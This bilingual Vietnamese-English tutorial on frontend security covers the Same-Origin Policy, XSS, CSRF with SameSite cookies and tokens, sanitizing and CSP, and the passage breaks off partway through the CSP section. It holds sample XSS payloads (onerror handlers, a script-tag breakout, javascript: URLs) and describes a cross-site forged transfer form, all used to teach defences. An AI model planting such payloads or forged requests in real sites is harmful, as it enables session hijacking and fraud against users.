---
title_vi: "Bảo mật frontend: XSS, CSRF, CSP"
title_en: "Frontend security: XSS, CSRF, CSP"
summary_vi: Frontend là nơi kẻ tấn công được chạy code trong trình duyệt của người dùng. Bài này mổ xẻ Same-Origin Policy chặn gì và không chặn gì, trình duyệt biến một chuỗi thành code ra sao (XSS), vì sao cookie tự đi theo request (CSRF) và SameSite quyết định thế nào, trình duyệt kiểm tra CSP từng thẻ script ra sao, cùng cách lưu token và các lỗ hổng phụ.
summary_en: The frontend is where an attacker gets to run code in your user's browser. This article takes apart what the Same-Origin Policy blocks and what it doesn't, how the browser turns a string into code (XSS), why cookies ride along with requests (CSRF) and how SameSite decides, how the browser checks CSP for each script, plus token storage and the smaller vulnerabilities.
tags: security, xss, csrf, csp, browser, interview
---

:::vi
## 1. Vì sao frontend cần quan tâm bảo mật?

Nhiều người nghĩ bảo mật là việc của backend: validate input, phân quyền, mã hóa. Nhưng trình duyệt là nơi chứa **phiên đăng nhập của người dùng**: cookie session, token, dữ liệu cá nhân đang hiển thị. Nếu kẻ tấn công chạy được JavaScript trên trang của bạn, họ làm được mọi thứ người dùng làm được: đọc dữ liệu, gửi request thay người dùng, đổi email khôi phục, chuyển tiền.

Mô hình bảo vệ nền tảng của trình duyệt là **Same-Origin Policy (SOP)**. Hầu hết tấn công frontend là cách **đi vòng qua** SOP:

- **XSS**: đưa script của kẻ tấn công vào **chính origin của bạn**. Với trình duyệt, script đó là "người nhà", nên SOP không còn tác dụng.
- **CSRF**: không cần đọc gì cả, chỉ cần khiến trình duyệt **gửi** một request kèm cookie tới origin của bạn. SOP chỉ chặn đọc, không chặn gửi.
- **Clickjacking**: nhúng trang của bạn vào iframe trong suốt rồi lừa người dùng click.

Để phòng thủ đúng, bạn cần hiểu chính xác SOP chặn cái gì, trình duyệt parse HTML thế nào, và khi nào cookie được đính kèm. Server vẫn là tuyến phòng thủ cuối (xem [bảo mật backend](#/backend/middle/backend-security)), nhưng frontend quyết định phần lớn chuyện XSS và cách lưu token.
:::
:::en
## 1. Why should the frontend care about security?

Many people think security is a backend job: validate input, check permissions, encrypt. But the browser is where the **user's session** lives: session cookies, tokens, personal data on screen. If an attacker can run JavaScript on your page, they can do anything the user can: read data, send requests as the user, change the recovery email, move money.

The browser's foundational protection is the **Same-Origin Policy (SOP)**. Most frontend attacks are ways **around** it:

- **XSS**: inject the attacker's script into **your own origin**. To the browser that script is "family", so the SOP no longer helps.
- **CSRF**: no need to read anything; just get the browser to **send** a request with cookies to your origin. The SOP blocks reading, not sending.
- **Clickjacking**: embed your page in a transparent iframe and trick the user into clicking.

To defend properly you need to know exactly what the SOP blocks, how the browser parses HTML, and when cookies get attached. The server is still the last line of defence (see [backend security](#/backend/middle/backend-security)), but the frontend decides most of the XSS story and how tokens are stored.
:::

:::vi
## 2. Same-Origin Policy: chặn đọc, không chặn gửi

**Origin** là bộ ba `scheme + host + port`. `https://app.example.com:443` và `https://api.example.com` là hai origin khác nhau; `http://` và `https://` của cùng một host cũng khác nhau.

**Site** là khái niệm rộng hơn: `scheme + registrable domain` (tên miền đăng ký được, còn gọi là eTLD+1). `app.example.com` và `api.example.com` khác origin nhưng **cùng site** `https://example.com`. Hai khái niệm này dễ nhầm, và nhầm là ra lỗ hổng: SOP dùng origin, còn cookie `SameSite` dùng site.

Điều quan trọng nhất về SOP là nó **không cấm mọi tương tác cross-origin**. Web được thiết kế để các trang liên kết và nhúng lẫn nhau. SOP chia tương tác thành ba loại:

| Loại tương tác / Interaction | Ví dụ / Example | SOP |
|---|---|---|
| Write: gửi đi / sending | link, form submit, redirect, `fetch` simple request | ✅ Allowed |
| Embed: nhúng / embedding | `<img>`, `<script src>`, `<link rel=stylesheet>`, `<iframe>` | ✅ Allowed |
| Read: đọc kết quả / reading | đọc response của `fetch`, đọc DOM của iframe khác origin | ❌ Blocked (unless CORS allows) |

Hãy đi qua một ví dụ cụ thể. `evil.com` chạy `fetch('https://bank.com/api/balance', { credentials: 'include' })`:

1. Trình duyệt **vẫn gửi request** tới `bank.com`. Request này là "simple request" (GET, không header lạ) nên không có preflight.
2. Cookie của `bank.com` có được đính kèm hay không phụ thuộc thuộc tính `SameSite` của cookie (mục 6), không phải SOP.
3. `bank.com` xử lý request và trả response.
4. Trình duyệt nhận response, kiểm tra header CORS. Không có `Access-Control-Allow-Origin: https://evil.com` thì trình duyệt **không đưa response cho JS** của `evil.com`. Promise reject với lỗi mạng.

Bước 1 và 3 là mấu chốt: server **đã xử lý request**. Nếu đó là request thay đổi dữ liệu, thiệt hại đã xảy ra dù kẻ tấn công không đọc được kết quả. Đây chính là nền móng của CSRF. Sơ đồ dưới đây tóm tắt chỗ SOP thực sự đứng.
:::
:::en
## 2. Same-Origin Policy: blocks reading, not sending

An **origin** is the triple `scheme + host + port`. `https://app.example.com:443` and `https://api.example.com` are different origins; `http://` and `https://` on the same host are different too.

A **site** is broader: `scheme + registrable domain` (the domain you can register, also called eTLD+1). `app.example.com` and `api.example.com` are different origins but the **same site**, `https://example.com`. The two are easy to confuse, and confusing them creates vulnerabilities: the SOP uses origins, while `SameSite` cookies use sites.

The most important fact about the SOP is that it **doesn't forbid all cross-origin interaction**. The web was designed for pages to link to and embed each other. The SOP splits interactions into three kinds:

| Loại tương tác / Interaction | Ví dụ / Example | SOP |
|---|---|---|
| Write: gửi đi / sending | link, form submit, redirect, `fetch` simple request | ✅ Allowed |
| Embed: nhúng / embedding | `<img>`, `<script src>`, `<link rel=stylesheet>`, `<iframe>` | ✅ Allowed |
| Read: đọc kết quả / reading | đọc response của `fetch`, đọc DOM của iframe khác origin | ❌ Blocked (unless CORS allows) |

Let's walk through a concrete case. `evil.com` runs `fetch('https://bank.com/api/balance', { credentials: 'include' })`:

1. The browser **still sends the request** to `bank.com`. It's a "simple request" (GET, no unusual headers), so there's no preflight.
2. Whether `bank.com`'s cookies are attached depends on the cookie's `SameSite` attribute (section 6), not on the SOP.
3. `bank.com` processes the request and returns a response.
4. The browser receives the response and checks the CORS headers. Without `Access-Control-Allow-Origin: https://evil.com`, the browser **won't hand the response to** `evil.com`'s JS. The promise rejects with a network error.

Steps 1 and 3 are the crux: the server **has already processed the request**. If it was a state-changing request, the damage is done even though the attacker never reads the result. That's the foundation of CSRF. The diagram below summarizes where the SOP actually stands.
:::

```mermaid
flowchart LR
    E["Script on evil.com"] -- "fetch / form / img" --> B["Browser network layer"]
    B -- "request is SENT (cookies depend on SameSite)" --> S["bank.com server"]
    S -- "response" --> B
    B --> C{"CORS allows evil.com?"}
    C -- "No" --> X["Response hidden from evil.com JS"]
    C -- "Yes" --> R["evil.com JS can read it"]
    S -. "side effects already happened" .-> D["Money moved, email changed"]
```

:::vi
## 3. XSS: trình duyệt biến một chuỗi thành code như thế nào

XSS (Cross-Site Scripting) xảy ra khi dữ liệu không tin cậy đi vào một chỗ mà trình duyệt **diễn giải nó như code** thay vì hiển thị như văn bản. Để hiểu vì sao, hãy xem trình duyệt làm gì khi gặp HTML:

1. **Tokenizer** đọc từng ký tự. Ký tự `<` theo sau bởi chữ cái chuyển nó sang trạng thái "đọc tên thẻ". Từ đây, chuỗi không còn là text mà là **cấu trúc**.
2. **Tree builder** tạo element từ token và gắn vào DOM. Thuộc tính như `onerror="..."` được lưu như event handler: chuỗi bên trong sẽ được biên dịch thành hàm JS khi sự kiện xảy ra.
3. Element được xử lý: `<img src=x>` bắt đầu tải ảnh; tải lỗi thì sự kiện `error` bắn ra và handler chạy **trên origin của trang**.

Vậy chỉ cần dữ liệu người dùng chứa `<` và được đưa vào HTML parser là đủ để "thoát" khỏi vai trò văn bản. Escape nghĩa là đổi `<` thành `&lt;`: tokenizer thấy `&lt;` thì tạo ký tự `<` trong **text node**, không bao giờ chuyển sang trạng thái thẻ.

Một chi tiết hay bị hỏi: gán `el.innerHTML = '<script>alert(1)</script>'` **không** chạy script. Chuẩn HTML đánh dấu thẻ `<script>` được chèn qua `innerHTML` là "đã bắt đầu", nên trình duyệt bỏ qua nó. Nhưng điều đó **không** làm `innerHTML` an toàn, vì `<img src=x onerror=alert(1)>` vẫn chạy qua đường event handler. Kẻ tấn công không cần thẻ `<script>`.

**Ba loại XSS** khác nhau ở chỗ payload đi đường nào tới HTML parser hoặc JS engine:

| Loại / Kind | Payload nằm ở / Payload lives in | Ví dụ / Example |
|---|---|---|
| **Stored** | Database, hiển thị cho mọi người xem / database, shown to every viewer | Comment chứa `<img src=x onerror=...>` |
| **Reflected** | Request (URL), server in lại ngay / request URL, echoed by the server | `/search?q=<script>...` in thẳng vào HTML |
| **DOM-based** | Chỉ ở client: JS đọc source rồi ghi vào sink / client only: JS reads a source, writes to a sink | `el.innerHTML = location.hash.slice(1)` |

Với DOM-based XSS, hãy nghĩ theo cặp **source → sink**. Source là nơi dữ liệu kẻ tấn công kiểm soát được: `location.hash`, `location.search`, `document.referrer`, `postMessage`, dữ liệu từ API. Sink là nơi dữ liệu bị diễn giải thành code: `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `new Function`, `setTimeout` với chuỗi, thuộc tính `href`/`src` nhận URL `javascript:`. Lỗi xảy ra khi có một đường đi từ source tới sink mà không qua bước làm sạch.

Sơ đồ dưới đây là vòng đời của một stored XSS, cho thấy vì sao một lỗi lưu dữ liệu ở một trang có thể chiếm phiên của mọi người xem trang khác.
:::
:::en
## 3. XSS: how the browser turns a string into code

XSS (Cross-Site Scripting) happens when untrusted data lands somewhere the browser **interprets it as code** instead of displaying it as text. To see why, look at what the browser does with HTML:

1. The **tokenizer** reads character by character. A `<` followed by a letter switches it into a "tag name" state. From here on, the string is no longer text but **structure**.
2. The **tree builder** creates elements from the tokens and attaches them to the DOM. Attributes like `onerror="..."` are stored as event handlers: the string inside gets compiled into a JS function when the event fires.
3. The element is processed: `<img src=x>` starts loading an image; when that fails, the `error` event fires and the handler runs **on the page's origin**.

So all it takes is user data containing `<` reaching the HTML parser for it to "escape" its role as text. Escaping means turning `<` into `&lt;`: when the tokenizer sees `&lt;` it emits a `<` character into a **text node** and never enters the tag state.

A detail that often comes up: assigning `el.innerHTML = '<script>alert(1)</script>'` does **not** run the script. The HTML standard marks `<script>` elements inserted via `innerHTML` as "already started", so the browser ignores them. That does **not** make `innerHTML` safe, because `<img src=x onerror=alert(1)>` still runs through the event handler path. Attackers don't need a `<script>` tag.

**The three kinds of XSS** differ in how the payload reaches the HTML parser or JS engine:

| Loại / Kind | Payload nằm ở / Payload lives in | Ví dụ / Example |
|---|---|---|
| **Stored** | Database, hiển thị cho mọi người xem / database, shown to every viewer | Comment chứa `<img src=x onerror=...>` |
| **Reflected** | Request (URL), server in lại ngay / request URL, echoed by the server | `/search?q=<script>...` in thẳng vào HTML |
| **DOM-based** | Chỉ ở client: JS đọc source rồi ghi vào sink / client only: JS reads a source, writes to a sink | `el.innerHTML = location.hash.slice(1)` |

For DOM-based XSS, think in **source → sink** pairs. A source is where attacker-controlled data comes from: `location.hash`, `location.search`, `document.referrer`, `postMessage`, API data. A sink is where data gets interpreted as code: `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `new Function`, `setTimeout` with a string, `href`/`src` attributes accepting `javascript:` URLs. The bug is any path from a source to a sink that skips sanitization.

The diagram below is the lifecycle of a stored XSS, showing why a storage bug on one page can hijack the session of everyone who views another.
:::

```mermaid
sequenceDiagram
    participant A as Attacker
    participant S as Server and DB
    participant V as Victim browser
    A->>S: POST comment with img onerror payload
    S->>S: store raw string without encoding
    V->>S: GET article page (with session cookie)
    S-->>V: HTML containing the raw payload
    V->>V: parser creates img element, load fails
    V->>V: onerror runs on the site origin
    V->>A: send data or perform actions as the victim
```

:::vi
## 4. Escape theo ngữ cảnh và React bảo vệ đến đâu

Không có một hàm "escape" dùng cho mọi chỗ. Cùng một chuỗi, mỗi **ngữ cảnh** trong trang có quy tắc riêng, vì mỗi chỗ do một parser khác nhau đọc:

| Ngữ cảnh / Context | Ký tự nguy hiểm / Dangerous | Cách đúng / Correct handling |
|---|---|---|
| HTML text | `<`, `&` | HTML entity encode, or `textContent` |
| HTML attribute | quote, `&` | Encode and always quote the attribute |
| URL in `href`/`src` | scheme `javascript:` | Parse with `new URL`, allow-list schemes |
| Inside `<script>` (JSON) | `</script>`, `<!--` | Serialize JSON and escape `<` as `\u003c` |
| CSS value | `url(`, `expression` | Avoid user input in CSS, allow-list values |

**React làm gì bên dưới?** Khi bạn viết `<p>{comment}</p>`, React không ghép chuỗi HTML. Nó tạo DOM node và gán text bằng API kiểu `textContent`/text node. HTML parser **không bao giờ chạy** trên giá trị đó, nên `<img onerror>` hiện ra nguyên văn. Với thuộc tính, React gọi `setAttribute(name, value)`: giá trị không thể "thoát" khỏi dấu nháy vì không có bước ghép chuỗi nào. Đây là bảo vệ ở tầng cơ chế, không phải nhờ regex.

Nhưng bảo vệ đó chỉ áp dụng cho text và cú pháp thuộc tính. Nó **không** hiểu ý nghĩa của giá trị:

- `dangerouslySetInnerHTML={{ __html: x }}` đưa `x` thẳng vào HTML parser (gán `innerHTML`).
- `href={userUrl}`: `setAttribute('href', 'javascript:alert(1)')` hoàn toàn hợp lệ về cú pháp. Khi click, trình duyệt chạy URL `javascript:` như script. React có cảnh báo trong môi trường dev cho URL `javascript:`, nhưng đừng dựa vào đó: hãy tự kiểm tra scheme.
- Dùng `ref` rồi gán `ref.current.innerHTML`, hoặc thư viện bên thứ ba render HTML (markdown, rich text editor).
- **SSR chèn state vào `<script>`**: `<script>window.__STATE__ = ${JSON.stringify(state)}</script>`. `JSON.stringify` không escape `</script>`. Nếu một chuỗi trong state chứa `</script><img src=x onerror=...>`, HTML tokenizer (vốn chạy trước JS parser) thấy `</script>` và **đóng thẻ script ngay giữa chuỗi JSON**, phần sau trở thành HTML. Cách sửa: thay `<` bằng `\u003c` sau khi stringify; JSON vẫn đúng nghĩa nhưng tokenizer không còn thấy thẻ đóng.
:::
:::en
## 4. Context-aware escaping and how far React protects you

There's no single "escape" function for everywhere. The same string has different rules in each **context** on the page, because each spot is read by a different parser:

| Ngữ cảnh / Context | Ký tự nguy hiểm / Dangerous | Cách đúng / Correct handling |
|---|---|---|
| HTML text | `<`, `&` | HTML entity encode, or `textContent` |
| HTML attribute | quote, `&` | Encode and always quote the attribute |
| URL in `href`/`src` | scheme `javascript:` | Parse with `new URL`, allow-list schemes |
| Inside `<script>` (JSON) | `</script>`, `<!--` | Serialize JSON and escape `<` as `\u003c` |
| CSS value | `url(`, `expression` | Avoid user input in CSS, allow-list values |

**What does React do underneath?** When you write `<p>{comment}</p>`, React doesn't concatenate HTML strings. It creates DOM nodes and sets text through `textContent`/text-node style APIs. The HTML parser **never runs** on that value, so `<img onerror>` shows up literally. For attributes React calls `setAttribute(name, value)`: the value can't "break out" of quotes because there's no string concatenation at all. This protection is structural, not a regex.

But it only covers text and attribute syntax. It doesn't understand what the value **means**:

- `dangerouslySetInnerHTML={{ __html: x }}` feeds `x` straight into the HTML parser (an `innerHTML` assignment).
- `href={userUrl}`: `setAttribute('href', 'javascript:alert(1)')` is syntactically fine. On click, the browser runs the `javascript:` URL as script. React warns about `javascript:` URLs in development, but don't rely on that: check the scheme yourself.
- Using a `ref` and assigning `ref.current.innerHTML`, or third-party libraries that render HTML (markdown, rich text editors).
- **SSR inlining state into `<script>`**: `<script>window.__STATE__ = ${JSON.stringify(state)}</script>`. `JSON.stringify` doesn't escape `</script>`. If a string in the state contains `</script><img src=x onerror=...>`, the HTML tokenizer (which runs before the JS parser) sees `</script>` and **closes the script element in the middle of the JSON string**; the rest becomes HTML. The fix: replace `<` with `\u003c` after stringifying; the JSON means the same thing but the tokenizer no longer sees a closing tag.
:::

```tsx
import DOMPurify from 'dompurify'

// ❌ DOM-based XSS: the hash is attacker-controlled (source → sink)
document.getElementById('greeting')!.innerHTML = decodeURIComponent(location.hash.slice(1))

// ✅ Text, not HTML: the parser never sees the value
document.getElementById('greeting')!.textContent = decodeURIComponent(location.hash.slice(1))

// ✅ Rendering user-supplied HTML (e.g. from a rich text editor)
function Comment({ html }: { html: string }) {
  const clean = DOMPurify.sanitize(html) // strips scripts, event handlers, javascript: URLs
  return <div dangerouslySetInnerHTML={{ __html: clean }} />
}

// ✅ Only allow safe URL schemes in links
function safeHref(raw: string): string {
  try {
    const url = new URL(raw, window.location.origin)
    return ['http:', 'https:', 'mailto:'].includes(url.protocol) ? url.href : '#'
  } catch {
    return '#'
  }
}

// ✅ SSR: inline state without letting "</script>" close the tag
function serializeState(state: unknown): string {
  return JSON.stringify(state).replace(/</g, '\\u003c')
}
```

:::vi
## 5. Sanitize và Trusted Types: khi buộc phải render HTML

Đôi khi bạn **phải** render HTML từ người dùng: bài viết từ rich text editor, markdown. Lúc này escape không dùng được (sẽ mất định dạng), nên cần **sanitize**: giữ lại thẻ an toàn, bỏ phần nguy hiểm. Một sanitizer như **DOMPurify** làm việc như sau:

1. **Parse bằng chính parser của trình duyệt** vào một document "trơ" (inert), ví dụ qua `DOMParser`. Document này không gắn vào trang, nên ảnh không tải, handler không chạy.
2. **Duyệt từng node** trong cây. Element không nằm trong allow-list (như `script`, `iframe`, `object`) bị xóa. Thuộc tính không được phép (mọi `on*`, `style` tùy cấu hình) bị gỡ.
3. **Kiểm tra thuộc tính URL** (`href`, `src`, `action`): scheme nguy hiểm như `javascript:` bị loại.
4. **Serialize** cây đã làm sạch thành chuỗi HTML (hoặc trả về DOM node nếu cấu hình).

Vì sao không tự viết regex? Vì regex không parse HTML giống trình duyệt. Trình duyệt chấp nhận rất nhiều dạng "lỗi": thuộc tính không có nháy, ký tự lạ giữa tên thẻ, entity encode trong URL (`jav&#x61;script:`). Dùng chính parser của trình duyệt là cách duy nhất đảm bảo sanitizer "nhìn" HTML giống hệt cách trình duyệt sẽ nhìn. Ngay cả vậy vẫn tồn tại lớp lỗi **mXSS** (mutation XSS): HTML sau khi serialize rồi parse lại có thể ra cây khác cây ban đầu. Đó là lý do phải dùng thư viện được bảo trì tích cực, cập nhật thường xuyên, và sanitize **ngay trước khi render**, không sanitize một lần lúc lưu rồi tin mãi.

**Trusted Types** tấn công vấn đề từ phía ngược lại. Khi bật qua CSP (`require-trusted-types-for 'script'`), trình duyệt **từ chối** gán chuỗi thường vào sink như `innerHTML`. Bạn phải đưa vào một object `TrustedHTML` do một **policy** bạn định nghĩa tạo ra (ví dụ policy gọi DOMPurify). Kết quả: mọi đường đi source → sink buộc phải qua vài chỗ tập trung, dễ review; một lỗi quên sanitize trở thành exception thay vì lỗ hổng. Trusted Types ban đầu chỉ có ở trình duyệt nhân Chromium; hãy kiểm tra mức hỗ trợ hiện tại trước khi dựa vào nó, và coi nó là lớp bổ sung.
:::
:::en
## 5. Sanitizing and Trusted Types: when you must render HTML

Sometimes you **must** render user HTML: posts from a rich text editor, markdown. Escaping doesn't work here (you'd lose the formatting), so you **sanitize**: keep safe tags, drop the dangerous parts. A sanitizer like **DOMPurify** works like this:

1. **Parse with the browser's own parser** into an "inert" document, e.g. via `DOMParser`. That document isn't attached to the page, so images don't load and handlers don't run.
2. **Walk every node** in the tree. Elements not on the allow-list (such as `script`, `iframe`, `object`) are removed. Disallowed attributes (every `on*`, `style` depending on config) are stripped.
3. **Check URL attributes** (`href`, `src`, `action`): dangerous schemes such as `javascript:` are dropped.
4. **Serialize** the cleaned tree back into an HTML string (or return DOM nodes if configured).

Why not write your own regex? Because a regex doesn't parse HTML the way the browser does. Browsers accept many "broken" forms: unquoted attributes, odd characters inside tag names, entity-encoded URLs (`jav&#x61;script:`). Using the browser's own parser is the only way to make the sanitizer "see" the HTML exactly as the browser will. Even then there's a class of bugs called **mXSS** (mutation XSS): HTML that is serialized and re-parsed can produce a different tree than the original. That's why you use an actively maintained library, keep it updated, and sanitize **right before rendering**, rather than once at save time and trusting it forever.

**Trusted Types** attacks the problem from the other end. When enabled via CSP (`require-trusted-types-for 'script'`), the browser **refuses** plain strings assigned to sinks like `innerHTML`. You must pass a `TrustedHTML` object created by a **policy** you define (for instance one that calls DOMPurify). The result: every source → sink path is forced through a few central, reviewable places; a forgotten sanitize becomes an exception instead of a vulnerability. Trusted Types started out as Chromium-only; check current support before relying on it, and treat it as an extra layer.
:::

:::vi
## 6. CSRF: vì sao cookie tự đi theo request, và SameSite chặn thế nào

CSRF (Cross-Site Request Forgery) khai thác một hành vi có từ thuở đầu của web: **trình duyệt tự đính kèm cookie của một domain vào mọi request tới domain đó**, bất kể request được khởi tạo từ trang nào. Từng bước của một vụ tấn công kinh điển:

1. Người dùng đăng nhập `bank.com`. Server set cookie `session=abc`.
2. Người dùng mở tab khác tới `evil.com`. Trang này chứa một form ẩn `action="https://bank.com/transfer" method="POST"` và một dòng JS gọi `form.submit()`.
3. Trình duyệt tạo request `POST /transfer` tới `bank.com`. Theo hành vi cổ điển, nó tra cookie jar, thấy `session=abc` của `bank.com` và **đính kèm**.
4. Server thấy session hợp lệ, không phân biệt được request do người dùng chủ động hay do trang khác kích hoạt, và chuyển tiền.
5. Kẻ tấn công không đọc được response (SOP), nhưng không cần.

Điều kiện để CSRF xảy ra: xác thực dựa trên thứ trình duyệt **tự gửi kèm** (cookie, HTTP Basic auth, đôi khi chứng chỉ client), và có endpoint gây tác dụng phụ mà kẻ tấn công đoán được tham số.

**SameSite** sửa đúng bước 3. Trước khi đính kèm cookie, trình duyệt so **site của trang khởi tạo** với **site của URL đích**. Nếu khác site (cross-site), nó áp dụng quy tắc theo giá trị `SameSite` của cookie:

| Request từ evil.com tới bank.com / Cross-site request | `Strict` | `Lax` | `None; Secure` |
|---|---|---|---|
| Click link, top-level GET navigation | ❌ | ✅ | ✅ |
| Form POST, top-level | ❌ | ❌ | ✅ |
| `fetch`/XHR, `<img>`, `<iframe>` | ❌ | ❌ | ✅ |

Vì sao `Lax` cho phép điều hướng GET top-level? Để người dùng click link từ email hay Google sang trang của bạn vẫn thấy mình đang đăng nhập. Đổi lại, nó chỉ an toàn nếu **GET không bao giờ thay đổi dữ liệu**. Chrome coi cookie không khai báo `SameSite` là `Lax`; không phải mọi trình duyệt đều làm vậy, nên luôn khai báo rõ ràng. `None` bắt buộc đi kèm `Secure`.

Giới hạn của SameSite nằm ở chữ "site": `blog.example.com` và `bank.example.com` cùng site, nên một subdomain bị chiếm (hoặc host nội dung người dùng) vẫn gửi được request kèm cookie `Strict`. Vì vậy SameSite là lớp mạnh nhưng không phải lớp duy nhất.

**CSRF token** bổ sung một bí mật mà trang khác không lấy được:

- **Synchronizer token**: server sinh token ngẫu nhiên gắn với session, nhúng vào trang hoặc trả qua API. Frontend gửi lại trong header (ví dụ `X-CSRF-Token`). Server so khớp. `evil.com` không đọc được token vì SOP chặn đọc trang/response của `bank.com`.
- **Double-submit cookie**: server set token vào một cookie **không** HttpOnly; JS của trang đọc cookie và copy vào header. Server kiểm tra header bằng cookie. `evil.com` gửi được cookie (tự động) nhưng không đọc được nó để đặt vào header. Nên ký token bằng HMAC gắn với session, vì một subdomain có thể ghi đè cookie.

Thêm hai lớp phụ: server kiểm tra header **`Origin`** (trình duyệt tự đặt, JS không giả được), và lợi dụng **CORS preflight**: request có `Content-Type: application/json` hoặc header tùy chỉnh không phải "simple request", nên trình duyệt hỏi server bằng `OPTIONS` trước; form HTML thì không thể tạo kiểu request đó. Sơ đồ dưới đây so sánh tấn công khi có và không có SameSite.
:::
:::en
## 6. CSRF: why cookies ride along, and how SameSite stops it

CSRF (Cross-Site Request Forgery) exploits a behaviour from the web's earliest days: **the browser attaches a domain's cookies to every request to that domain**, no matter which page initiated it. Step by step, a classic attack:

1. The user logs in to `bank.com`. The server sets the cookie `session=abc`.
2. The user opens another tab on `evil.com`. That page contains a hidden form `action="https://bank.com/transfer" method="POST"` and a line of JS calling `form.submit()`.
3. The browser builds a `POST /transfer` request to `bank.com`. Under the classic behaviour it looks up the cookie jar, finds `bank.com`'s `session=abc`, and **attaches it**.
4. The server sees a valid session, can't tell whether the user initiated the request or another page did, and moves the money.
5. The attacker can't read the response (SOP), but doesn't need to.

CSRF requires: authentication based on something the browser **sends automatically** (cookies, HTTP Basic auth, sometimes client certificates), and a side-effecting endpoint whose parameters the attacker can guess.

**SameSite** fixes exactly step 3. Before attaching a cookie, the browser compares the **site of the initiating page** with the **site of the target URL**. If they differ (cross-site), it applies the rule for the cookie's `SameSite` value:

| Request từ evil.com tới bank.com / Cross-site request | `Strict` | `Lax` | `None; Secure` |
|---|---|---|---|
| Click link, top-level GET navigation | ❌ | ✅ | ✅ |
| Form POST, top-level | ❌ | ❌ | ✅ |
| `fetch`/XHR, `<img>`, `<iframe>` | ❌ | ❌ | ✅ |

Why does `Lax` allow top-level GET navigations? So users clicking a link from an email or a search result still arrive logged in. The trade-off is that it's only safe if **GET never changes state**. Chrome treats cookies without a `SameSite` attribute as `Lax`; not every browser does, so always set it explicitly. `None` requires `Secure`.

SameSite's limit is the word "site": `blog.example.com` and `bank.example.com` are the same site, so a compromised subdomain (or one hosting user content) can still send requests carrying `Strict` cookies. So SameSite is a strong layer, but not the only one.

**CSRF tokens** add a secret another page can't obtain:

- **Synchronizer token**: the server generates a random token bound to the session and embeds it in the page or returns it from an API. The frontend sends it back in a header (e.g. `X-CSRF-Token`). The server compares. `evil.com` can't read the token because the SOP blocks reading `bank.com`'s pages and responses.
- **Double-submit cookie**: the server sets the token in a **non**-HttpOnly cookie; the page's JS reads it and copies it into a header. The server checks the header against the cookie. `evil.com` can make the cookie be sent (automatically) but can't read it to put it in a header. Sign the token with an HMAC bound to the session, because a subdomain can overwrite cookies.

Two extra layers: the server checks the **`Origin`** header (set by the browser, not forgeable from JS), and **CORS preflight**: a request with `Content-Type: application/json` or a custom header isn't a "simple request", so the browser asks the server with `OPTIONS` first; an HTML form can't produce such a request. The diagram below compares the attack with and without SameSite.
:::

```mermaid
sequenceDiagram
    participant U as User browser
    participant E as evil.com
    participant B as bank.com
    U->>B: login
    B-->>U: Set-Cookie session=abc SameSite=Lax
    U->>E: open evil.com in another tab
    E-->>U: page with hidden auto-submit POST form
    U->>U: cross-site POST, SameSite=Lax so cookie withheld
    U->>B: POST /transfer without session cookie
    B-->>U: 401 Unauthorized, nothing happens
    Note over U,B: Without SameSite the cookie is attached and the transfer succeeds
```

```ts
// Frontend side of a synchronizer-token setup
let csrfToken: string | null = null

async function getCsrfToken(): Promise<string> {
  if (!csrfToken) {
    const res = await fetch('/api/csrf', { credentials: 'same-origin' })
    csrfToken = (await res.json()).token
  }
  return csrfToken!
}

export async function apiPost(path: string, body: unknown) {
  return fetch(path, {
    method: 'POST',
    credentials: 'same-origin',
    headers: {
      'Content-Type': 'application/json', // non-simple request: forms can't forge it
      'X-CSRF-Token': await getCsrfToken(),
    },
    body: JSON.stringify(body),
  })
}
```

:::vi
## 7. CSP: trình duyệt kiểm tra từng script như thế nào

**Content Security Policy** là một response header nói với trình duyệt: "trang này chỉ được chạy script và tải tài nguyên từ những nguồn sau". CSP không ngăn kẻ tấn công **chèn** HTML, nó ngăn HTML được chèn **có hiệu lực**. Vì vậy nó là lớp phòng thủ chiều sâu, không thay thế việc escape đúng.

Khi trình duyệt nhận response có header CSP, nó lưu policy cho document. Sau đó, **mỗi lần sắp chạy một script**, nó đi qua các bước:

1. **Script inline** (`<script>...</script>`, handler `onclick="..."`, URL `javascript:`): chỉ chạy nếu policy có `'unsafe-inline'`, hoặc script mang `nonce` khớp, hoặc hash nội dung khớp một `'sha256-...'` trong policy. Inline event handler không mang nonce được, nên với strict CSP chúng luôn bị chặn.
2. **Script ngoài** (`<script src>`): kiểm tra nonce trước. Không có nonce thì so URL với danh sách nguồn (`'self'`, domain).
3. **`'strict-dynamic'`**: nếu có, danh sách domain và `'self'` bị **bỏ qua**. Thay vào đó, script đã được tin (nhờ nonce/hash) được phép tạo script mới bằng `document.createElement('script')`, và script mới kế thừa niềm tin. Script do parser chèn (ví dụ qua `document.write`) không được kế thừa.
4. **`eval` và `new Function`**: bị chặn trừ khi có `'unsafe-eval'`.
5. Vi phạm: script không chạy, trình duyệt bắn sự kiện `securitypolicyviolation` và gửi báo cáo nếu có `report-to`/`report-uri`.

**Vì sao nonce tốt hơn allow-list domain?** Allow-list kiểu `script-src 'self' cdn.example.com` nghe chặt, nhưng nếu bất kỳ URL nào trên domain được phép có thể trả về JS mà kẻ tấn công điều khiển (một endpoint JSONP, một thư viện cũ trên CDN công cộng có gadget thực thi template), kẻ tấn công chỉ cần chèn `<script src="https://cdn.example.com/...">` hợp lệ là bypass. Nonce thì khác: server sinh giá trị ngẫu nhiên **mới cho mỗi response**, kẻ tấn công chèn HTML không đoán được, nên script chèn vào luôn thiếu nonce đúng. Nonce cố định giữa các response thì mất hết ý nghĩa.

Các directive khác hay dùng: `object-src 'none'` (chặn plugin), `base-uri 'none'` (chặn kẻ tấn công chèn `<base href>` làm mọi đường dẫn tương đối trỏ sang server của họ), `frame-ancestors` (ai được nhúng trang vào iframe, chống clickjacking, thay thế `X-Frame-Options`), `connect-src` (endpoint cho `fetch`/WebSocket, hạn chế đường gửi dữ liệu ra ngoài).

Triển khai trên app đang chạy: bật `Content-Security-Policy-Report-Only` trước. Ở chế độ này trình duyệt chạy qua đúng các bước trên nhưng **chỉ báo cáo**, không chặn. Bạn thu thập vi phạm, chuyển inline script và inline handler sang file hoặc gắn nonce, rồi mới chuyển sang header enforce. Sơ đồ dưới đây là quyết định của trình duyệt cho một script.
:::
:::en
## 7. CSP: how the browser checks each script

**Content Security Policy** is a response header telling the browser: "this page may only run scripts and load resources from these sources". CSP doesn't stop an attacker from **injecting** HTML; it stops the injected HTML from **taking effect**. That makes it defence in depth, not a replacement for proper escaping.

When the browser receives a response with a CSP header, it stores the policy for the document. Then, **every time it's about to run a script**, it goes through these steps:

